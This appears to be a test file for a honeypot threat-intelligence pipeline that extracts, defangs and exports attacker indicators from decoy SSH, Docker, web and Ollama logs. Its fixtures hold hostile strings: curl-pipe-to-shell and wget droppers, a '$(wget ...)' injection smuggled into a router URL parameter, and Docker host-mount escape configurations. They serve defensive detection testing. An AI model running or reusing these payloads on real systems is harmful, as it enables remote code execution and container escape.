import json

from conftest import TARGET, emit
from scripts.common import NY_SSH, defang, empty_state
from scripts.export_feeds import export
from scripts.extract_iocs import extract


def test_incomplete_transfers_keep_url_but_do_not_publish_hash(tmp_path):
    base = {"timestamp": f"{TARGET}T01:00:00Z", "src_ip": "45.142.212.21", "session": "test"}
    emit(tmp_path, NY_SSH, TARGET, [
        {**base, "eventid": "cowrie.session.file_upload", "partial": True, "shasum": "a" * 64},
        {**base, "eventid": "cowrie.session.file_download", "truncated": True,
         "shasum": "b" * 64, "url": "https://45.142.212.22/truncated"},
        {**base, "eventid": "cowrie.session.file_upload", "capture_complete": False, "shasum": "c" * 64},
        {**base, "eventid": "cowrie.session.file_upload", "capture_complete": True, "shasum": "d" * 64},
    ])
    state = empty_state()
    extract(TARGET, tmp_path, state)
    assert set(state["hashes"]) == {"d" * 64}
    assert state["ips"][base["src_ip"]]["sample_hashes"] == ["d" * 64]
    delivery = state["days"][str(TARGET)]["payload_delivery"]
    assert len(delivery) == 1
    assert next(iter(delivery.values()))["outcomes"] == ["attempted"]
    assert next(iter(delivery.values()))["sha256"] == []


def test_classification(sample, tmp_path):
    _, state = sample
    export(state, TARGET, tmp_path)
    blocklist = (tmp_path / "high-confidence-ips-24h.txt").read_text().splitlines()
    assert sorted(line for line in blocklist if not line.startswith("#")) == [
        "194.180.49.82", "2606:4700::1111", "45.142.212.21"]
    for feed, technique in (("gpu-miner-iocs", "T1082"), ("ollama-abusers-7d", "T1595"),
                            ("docker-escapes-7d", "T1611"), ("hassh-7d", "T1110")):
        payload = json.loads((tmp_path / f"{feed}.json").read_text())
        assert payload["count"] == 1
        assert technique in payload["items"][0]["mitre"]
    assert set(state["hashes"]) == {"a" * 64, "b" * 64}
    assert state["hashes"]["a" * 64]["defanged_urls"] == ["hxxp://194.180.49[.]82/path.sh"]


def test_defang():
    assert defang("HTTP://194.180.49.82/x.sh") == "hxxp://194.180.49[.]82/x.sh"
    assert defang("https://example.com:8443/a.b?x=c.d") == "hxxps://example[.]com:8443/a.b?x=c.d"
    assert defang("ftp://user:pass@example.com/a") == "fxp://example[.]com/a"


def test_auth_requires_prior_login_in_same_session(tmp_path):
    rows = []
    for address, events in {
        "45.142.212.19": [("login.success", "a"), ("command.input", "a")],
        "45.142.212.20": [("command.input", "b"), ("login.success", "b")],
        "45.142.212.21": [("login.success", "c"), ("command.input", "d")],
        "45.142.212.22": [("login.success", "e"), ("command.hybrid", "e")],
    }.items():
        for index, (eventid, session) in enumerate(events):
            rows.append(dict(src_ip=address, eventid=f"cowrie.{eventid}", session=session,
                             timestamp=f"{TARGET}T00:00:0{index}Z", provenance="llm_simulated"))
    emit(tmp_path, "cowrie-hybrid", TARGET, rows)
    state = empty_state()
    extract(TARGET, tmp_path, state)
    assert [ip for ip, row in state["ips"].items() if row["high_confidence"]] == ["45.142.212.19"]


def test_native_docker_deployment_fields_and_validation_flag(tmp_path):
    emit(tmp_path, "docker-decoy", TARGET, [
        {"timestamp": f"{TARGET}T01:00:00Z", "src_ip": "45.142.212.20",
         "deployment": {"Binds": ["/:/host:rw"]}},
        {"timestamp": f"{TARGET}T01:01:00Z", "src_ip": "45.142.212.21",
         "deployment": {"Privileged": True}},
        {"timestamp": f"{TARGET}T01:02:00Z", "src_ip": "45.142.212.22",
         "method": "POST", "path": "/v1.41/containers/create", "validation": True},
    ])
    state = empty_state()
    extract(TARGET, tmp_path, state)
    assert set(state["ips"]) == {"45.142.212.20", "45.142.212.21"}
    assert all(row["high_confidence"] for row in state["ips"].values())


def test_payload_delivery_outcomes_hygiene_and_sessions(tmp_path):
    from datetime import timedelta

    from scripts.extract_iocs import window_rows

    def event(day, session, eventid, **fields):
        return dict(src_ip="45.142.212.19", timestamp=f"{day}T01:00:00Z",
                    session=session, eventid=f"cowrie.{eventid}", **fields)

    first = TARGET - timedelta(days=1)
    emit(tmp_path, "cowrie-hybrid", first, [
        event(first, "a", "command.input",
              input="wget https://user:pass@EXAMPLE.NET:443/tool.sh?token=secret#fragment"),
        event(first, "a", "session.file_download.failed", url="https://example.net/tool.sh"),
        event(first, "validation", "command.input", input="wget https://example.net/validation"),
        event(first, "validation", "command.input", input="touch DASHBOARD_VALIDATION_test.bin"),
        event(first, "a", "command.hybrid", provenance="llm_simulated", input="wget https://example.net/simulated"),
        event(first, "a", "command.input", input="echo wget https://example.net/echoed"),
    ])
    emit(tmp_path, "cowrie-hybrid", TARGET, [
        event(TARGET, "a", "session.file_download", url="https://example.net/tool.sh", shasum="e" * 64),
        event(TARGET, "b", "command.input", input="curl https://example.net/tool.sh"),
        event(TARGET, "b", "session.file_download", url="https://example.net/part.sh", shasum="f" * 64,
              truncated=True),
        event(TARGET, "b", "command.input", input="curl http://127.0.0.1/local"),
    ])
    state = empty_state()
    extract(first, tmp_path, state)
    extract(TARGET, tmp_path, state)
    export(state, TARGET, tmp_path / "feeds")
    output = (tmp_path / "feeds/payload-delivery-7d.json").read_text()
    payload = json.loads(output)
    assert all(value not in output for value in ("secret", "pass", "fragment", "validation", "simulated", "echoed"))
    assert "sessions" not in output
    assert payload["count"] == 2
    by_url = {row["url_defanged"]: row for row in payload["items"]}
    item = by_url["hxxps://example[.]net/tool.sh"]
    assert item["outcomes"] == ["attempted", "captured"]
    assert item["session_count"] == 2
    assert item["sha256"] == ["e" * 64]
    assert by_url["hxxps://example[.]net/part.sh"]["sha256"] == []
    assert not window_rows(state, TARGET + timedelta(days=7), "payload_delivery", 7)


def test_shell_expansion_and_trailing_punctuation_in_urls():
    from scripts.common import urls

    assert urls(
        r"wget http://5.189.149.171/f/brute/m/.16_$(uname -m); "
        r"curl https://example.net/payload-${ARCH}; (wget https://example.org/file); "
        r"wget https://example.com/file],. && wget ftp://example.com/file\$ARCH"
    ) == {
        "hxxp://5.189.149[.]171/f/brute/m/.16_",
        "hxxps://example[.]net/payload-",
        "hxxps://example[.]org/file",
        "hxxps://example[.]com/file",
        "fxp://example[.]com/file",
    }
    assert urls("curl http://[2606:4700::1111]") == {"hxxp://[2606:4700::1111]"}


def test_docker_payload_delivery_export_and_service_merge(tmp_path):
    import csv

    address = "45.142.212.20"
    base = {"timestamp": f"{TARGET}T01:00:00Z", "src_ip": address}
    raw = "http://192.227.253.100/worker/abc/dk.sh"
    emit(tmp_path, "docker-decoy", TARGET, [{
        **base, "method": "POST", "path": "/containers/create",
        "deployment": {"Cmd": ["sh", "-c", f"curl -sL {raw} | sh"],
                       "Entrypoint": "wget http://192.227.253.100/entry",
                       "Env": ["BOOTSTRAP=wget 192.227.253.100/env", "RECON=curl ipinfo.io/org"]},
    }])
    emit(tmp_path, NY_SSH, TARGET, [
        {**base, "src_ip": "45.142.212.21", "eventid": "cowrie.command.input",
         "input": "curl ipinfo.io/org"},
        {**base, "src_ip": "45.142.212.22", "eventid": "cowrie.command.input",
         "input": f"wget {raw}"},
    ])
    state = empty_state()
    extract(TARGET, tmp_path, state)
    assert state["ips"][address]["tags"] == ["docker-escape", "payload-fetch"]
    assert state["ips"]["45.142.212.21"]["tags"] == []
    output = tmp_path / "feeds"
    export(state, TARGET, output)
    data = (output / "payload-delivery-7d.json").read_text()
    rows = {row["url_defanged"]: row for row in json.loads(data)["items"]}
    assert len(rows) == 3
    assert rows["hxxp://192.227.253[.]100/entry"]["services"] == ["docker-decoy"]
    assert rows["hxxp://192.227.253[.]100/env"]["services"] == ["docker-decoy"]
    assert rows[defang(raw)]["services"] == ["cowrie-ssh", "docker-decoy"]
    assert set(state["ips"][address]["sample_urls_defanged"]) == rows.keys()
    assert raw not in data and "ipinfo" not in data
    with (output / "payload-delivery-7d.csv").open(newline="") as handle:
        csv_rows = {row["url_defanged"]: row for row in csv.DictReader(handle)}
    assert csv_rows["hxxp://192.227.253[.]100/entry"]["services"] == "docker-decoy"

    for row in state["days"][str(TARGET)]["payload_delivery"].values():
        del row["services"]
        row.pop("shared_hosting", None)
    export(state, TARGET, output)
    assert all(row["services"] == [] and row["shared_hosting"] is False for row in json.loads(
        (output / "payload-delivery-7d.json").read_text())["items"])


def test_http_decoy_payloads_and_confidence_guards(tmp_path, monkeypatch):
    import socket
    from datetime import datetime
    from urllib.parse import quote_plus

    def no_network(*args, **kwargs):
        raise AssertionError("passive extraction attempted outbound network access")

    monkeypatch.setattr(socket, "socket", no_network)
    monkeypatch.setattr(socket, "getaddrinfo", no_network)
    timestamp = f"{TARGET}T01:00:00Z"
    epoch = datetime.fromisoformat(timestamp).timestamp()
    attack = "$(wget https://raw.githubusercontent.com/user/repo/main/drop.sh)"
    encoded = quote_plus(quote_plus(attack))
    uri = f"/cgi-bin/luci/;stok=abc?name={encoded}"
    galah_time = f"{TARGET} 01:00:00.123456789 +0000 UTC m=+79.615566008"

    def galah(address, method, path, body="", agent="", headers=None):
        return {"srcIP": address, "eventTime": galah_time,
                "httpRequest": {"request": path, "method": method, "body": body,
                                "headers": headers or {}, "userAgent": agent}}

    emit(tmp_path, "galah-ny", TARGET, [
        galah("45.142.212.23", "POST", "/cgi-bin/luci/;stok=abc", json.dumps({"value": attack})),
        galah("45.142.212.24", "CONNECT", "httpbin.org:443", attack),
        galah("45.142.212.25", "GET", uri, agent="NY-LuCI-validation/1"),
        galah("45.142.212.26", "GET", uri, headers={"User-Agent": ["NYC-cutover-validation"]}),
    ])
    emit(tmp_path, "web-decoy", TARGET, [
        {"ts": epoch, "request": {"remote_ip": "45.142.212.27", "uri": uri, "method": "POST"}},
        {"ts": epoch, "status": 404, "request": {"remote_ip": "45.142.212.28", "uri": "/",
            "method": "GET", "headers": {"Referer": ["https://google.com/search?q=x"],
                                          "User-Agent": ["wget https://example.net/noise"]}}},
        {"ts": epoch, "status": 404, "request": {"remote_ip": "45.142.212.31", "uri": "/",
            "method": "GET", "headers": {"X-Query": [encoded]}}},
    ])
    emit(tmp_path, "web-decoy-app", TARGET, [
        {"timestamp": timestamp, "remote_ip": "45.142.212.29", "path": "/cgi-bin/luci/;stok=abc",
         "method": "POST", "body": f"parameter={encoded}", "user_agent": "test"},
        {"timestamp": timestamp, "remote_ip": "45.142.212.32", "path": "/v1/chat/completions",
         "method": "POST", "body": json.dumps({"messages": [{"content": "curl http://103.153.68.126/prompt"}]})},
    ])
    emit(tmp_path, "ollama-decoy", TARGET, [
        {"timestamp": timestamp, "src_ip": "45.142.212.30", "path": "/api/generate",
         "prompt": "curl http://103.153.68.126/prompt"},
    ])
    state = empty_state()
    extract(TARGET, tmp_path, state)
    ips = state["ips"]
    assert "45.142.212.25" not in ips and "45.142.212.26" not in ips
    for suffix in (23, 27, 29, 31):
        assert ips[f"45.142.212.{suffix}"]["tags"] == ["payload-fetch"]
    for suffix in (24, 28, 32):
        assert not ips[f"45.142.212.{suffix}"]["high_confidence"]
    assert ips["45.142.212.30"]["tags"] == ["ollama-abuse"]
    assert ips["45.142.212.30"]["sample_urls_defanged"] == []
    output = tmp_path / "feeds"
    export(state, TARGET, output)
    row, = json.loads((output / "payload-delivery-7d.json").read_text())["items"]
    assert row["services"] == ["galah-ny", "web-decoy", "web-decoy-app"]
    assert row["shared_hosting"] is True
    assert row["url_defanged"] == "hxxps://raw.githubusercontent[.]com/user/repo/main/drop.sh"

    high_confidence = (output / "high-confidence-ips-24h.txt").read_text().splitlines()
    assert all(f"45.142.212.{suffix}" not in high_confidence for suffix in (24, 25, 26, 28, 32))
    assert "45.142.212.27" in high_confidence
